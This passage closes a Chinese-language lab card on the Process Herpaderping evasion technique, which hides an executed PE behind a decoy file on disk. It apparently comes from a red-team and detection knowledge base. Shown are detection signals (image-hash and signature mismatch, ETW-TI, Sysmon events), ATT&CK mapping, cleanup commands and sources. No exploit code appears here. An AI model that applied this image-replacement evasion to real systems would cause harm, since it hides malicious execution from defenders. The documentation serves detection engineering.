- **文件改写、映像哈希与签名校验不一致**：磁盘上 `.herp.tmp` 的 SHA-256、文件大小与 `<DECOY_FILE>` 一致，`WinVerifyTrust`/签名校验结果对应诱饵（通常无有效签名或校验失败）；而进程 `PEB.ImageBaseAddress` 处 `MEM_IMAGE` 映像的 PE 头、节内容、入口点来自 `<PAYLOAD_PE>`，`QueryFullProcessImageNameW`/`GetProcessImageFileName` 仍指向该路径。检测侧可对比「进程映像路径磁盘哈希/签名」与「内存映像节哈希」，或在文件写事件发生时用 minifilter 写时快照保存原 PE 字节；内核回调只在进程创建时读磁盘的假设会被本链绕过。库内 [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md) 第 1、2、5、6 节给出该族观测方向与 PEB/映像一致性验证思路。
- **ETW-TI 与本程序自产日志**：具备 `Microsoft-Windows-Threat-Intelligence` 专用消费者能力的 EDR 可观测 `NtCreateSection(SEC_IMAGE)`、`NtCreateProcessEx`、`NtCreateThreadEx`、`NtAllocateVirtualMemory`、`NtWriteVirtualMemory`；普通 ETW/Sysmon 会话收不到 ETW-TI（库内检测映射第 5 节）。工具自身启动产生 Sysmon 1/4688，`CommandLine` 含 `--payload`、`--decoy`、`--wait-ms`；`stderr` JSON Lines 事件序列可与文件事件按时间与路径对齐；程序不写注册表、不创建服务、不建立网络连接。
- **ATT&CK 回填**：`T1055`（Process Injection）与 `T1055.012`（Process Injection: Process Hollowing，[官方页](https://attack.mitre.org/techniques/T1055/012/)）覆盖由 Section 创建并注入执行的映像替换族；`T1564`（Hide Artifacts，[官方页](https://attack.mitre.org/techniques/T1564/)，库内 [T1564-隐藏文件流与排除路径测试注释](../../../EDR对抗与终端监控/T1564-隐藏文件流与排除路径测试注释.md)）覆盖「磁盘以无害内容隐藏真实执行映像」的隐藏意图。官方未单列 Herpaderping 子技术，精确子技术归属、SIGMA 规则编号与命中阈值：**写卡时回填**（未在本机实测）。

## 清理与回滚

- 程序内清理：任何失败路径均关闭 `hThread`、`hProcess`、`hSection`、`hFile`、`hOver`、`hCheck` 并释放远端参数页（`ParamsGuard`）；等待超时或子进程退出码非 0 时 `TerminateProcess` 本卡创建的测试子进程并等待回收；`TargetCleanup` 在句柄全部关闭后删除 `.herp.tmp`。原 `<PAYLOAD_PE>` 与 `<DECOY_FILE>` 不被改写，无需还原；若删除 `.herp.tmp` 返回错误，日志记 `cleanup.warn`，按下面手工步骤处理。
- 手工复核与残留清理：若工具被强行终止，`.herp.tmp` 可能残留且磁盘内容为诱饵；确认是本卡派生路径后执行 `del "<PAYLOAD_PE 所在目录>\demo.exe.herp.tmp"` 或 PowerShell `Remove-Item -LiteralPath '<PAYLOAD_PE 所在目录>\demo.exe.herp.tmp' -Force`。若子进程残留，只按本卡实际创建的测试子进程 PID 结束，例如 `taskkill /PID 1234 /F` 或 `Stop-Process -Id 1234 -Force`；不要按映像名批量结束系统进程。最稳妥做法是关闭隔离虚拟机并恢复测试前快照。
- 删除测试文件与产物：删除靶场中的自备 `<PAYLOAD_PE>`、`<DECOY_FILE>`、编译产物 `ProcessHerpaderping.exe` 与 `.obj`、临时 `cskf.json`、重定向的 `stderr` 日志与自检脚本；核对工作目录与仓库中只保留本卡 Markdown，没有二进制、PE 样本、诱饵文件与日志。
- 清理环境变量与配置：PowerShell `Remove-Item Env:CSKF_PAYLOAD_PE, Env:CSKF_DECOY_FILE, Env:CSKF_LOG_LEVEL, Env:CSKF_CONFIG`（或逐个 `Remove-Item Env:CSKF_*`），Bash `unset CSKF_PAYLOAD_PE CSKF_DECOY_FILE CSKF_LOG_LEVEL CSKF_CONFIG`，并在新开 shell 中用 `Get-ChildItem Env:CSKF_*` 确认不存在。
- 恢复观测配置：若为采集事件临时调整过 Sysmon 配置，用 `sysmon64 -c` 加备份配置文件路径重新加载或恢复快照，删除采集到的 evtx 副本与临时日志，复核 Sysmon 配置与测试前一致、无本卡工具与测试子进程残留。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符表、四层配置注入、JSON Lines 日志字段、退出码 0–4 与错误短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-23 需求行、调用链与检测观测要求；本次只写卡文件，未改 README 与交接表。
- [免杀与终端规避代码卡 README](../README.md)：`注入/` 子目录用途与 R-C2X-23 行。
- [免杀与终端规避 README](../../README.md)、[检测响应 README](../../../README.md)：主题目录与相邻入口。
- [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[机制与源码拆解](../../../内存与执行环境/进程注入家族/机制与源码拆解.md)、[进程幽灵化-hollowing 家族拆解注释](../../../内存与执行环境/进程注入家族/拆解注释/进程幽灵化-hollowing家族.md)：Herpaderping 与 Ghosting/Doppelganging 的调用链、Sysmon 11/25 与盲区说明。
- [Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[Sigma 规则](../../../Sigma规则/README.md)：4688、Sysmon 1/2/7/11/25 分工与采集配置。
- [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[T1564-隐藏文件流与排除路径测试注释](../../../EDR对抗与终端监控/T1564-隐藏文件流与排除路径测试注释.md)：ATT&CK 子技术与隐藏意图对照。
- [SysinternalsSysmon说明/可读原文.md](../../../../参考资料/引用原文/SysinternalsSysmon说明/可读原文.md)：Sysmon 事件编号与 ProcessTampering 语义。

### 官方文档与上游机制参考

下表列标题、发布者、原始地址、版本与取得日期；版本与核对口径沿用库内 D02 第 8 节与检测映射的 2026-12-22 记录，本次写卡仅静态撰写，未联网复核单页内容，也未编译或运行注入代码。

| 标题 | 发布者 | 原始地址 | 版本 | 取得日期 | 许可/说明 |
| --- | --- | --- | --- | --- | --- |
| ZwCreateSection（NtCreateSection 内核文档） | Microsoft | <https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-zwcreatesection> | WDK 文档；2026-12-22 按库内口径列入 | 2026-12-22 | Microsoft 文档条款；`SEC_IMAGE` 与文件句柄要求 |
| ZwCreateProcessEx（NtCreateProcessEx 内核文档） | Microsoft | <https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/nf-ntddk-zwcreateprocessex> | WDK 文档；2026-12-22 按库内口径列入 | 2026-12-22 | Microsoft 文档条款；`SectionHandle` 与 9 参数签名 |
| ZwCreateThreadEx（NtCreateThreadEx 内核文档） | Microsoft | <https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/nf-ntddk-zwcreatethreadex> | WDK 文档；2026-12-22 按库内口径列入 | 2026-12-22 | Microsoft 文档条款；首线程入口与参数传递 |
| CreateFileW / WriteFile / FlushFileBuffers | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilew> | Win32 文档；Windows SDK 10.0.22621 | 2026-12-22 | Microsoft 文档条款；共享标志、`CREATE_NEW`、`TRUNCATE_EXISTING` |
| Sysmon events / Sysmon | Microsoft Sysinternals | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> | v15.31（页面版本，沿用库内记录） | 2026-12-22 | Microsoft 文档条款；事件 1/2/7/11/25 语义 |
| Windows SDK Downloads | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> | SDK 10.0.22621（D02 基线） | 2026-12-22 | Microsoft 文档条款；编译依赖 |
| Process Injection: Process Hollowing（T1055.012） | MITRE | <https://attack.mitre.org/techniques/T1055/012/> | 页面版本 2.0（沿用库内记录） | 2026-12-22 | CC BY-SA 4.0； technique 对照 |
| Hide Artifacts（T1564） | MITRE | <https://attack.mitre.org/techniques/T1564/> | 页面版本按库内 T1564 记录 | 2026-12-22 | CC BY-SA 4.0；隐藏意图对照 |
| Process Herpaderping（机制参考，未复制源码） | jxy-s | <https://github.com/jxy-s/process-herpaderping> | 提交版本待核实 | 2026-12-22 | MIT（上游仓库）；仅作 `SEC_IMAGE` + 文件覆写机制参考 |

未核实事项与未实测分支：`<DECOY_FILE>` 尚未登记进 D02 第 2 节固定占位符表，待维护者合并时补登记；`NtCreateProcessEx` + `NtCreateThreadEx` 在各 Windows 10/11 build 上触发 Sysmon 1/2/7/11/25 的实际条件与字段枚举；`ERROR_USER_MAPPED_FILE`（1224）的出现时序与 NTFS/Cache Manager 缓存一致性；磁盘诱饵与 `MEM_IMAGE` 映像哈希、签名校验的目标侧实测差异；SIGMA 规则命中阈值与精确 ATT&CK 子技术归属；上游 Process Herpaderping 的具体提交版本号。以上均为「写卡时回填」，本卡证据状态为「文档核对」。

### 许可

本文与所附源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、事件编号、API 名称、Windows SDK/MSVC 版本号、MITRE ATT&CK 编号、上游仓库名与 URL 归各自发布方所有，仅作出处标注与事实核对；第三方文档与源码的使用与分发遵守其原许可。文中不包含真实地址、令牌、凭据、密钥、主机名与真实恶意 PE，示例路径、基址、PID 与日志时间戳均为虚构。

取得日期：2026-12-22。
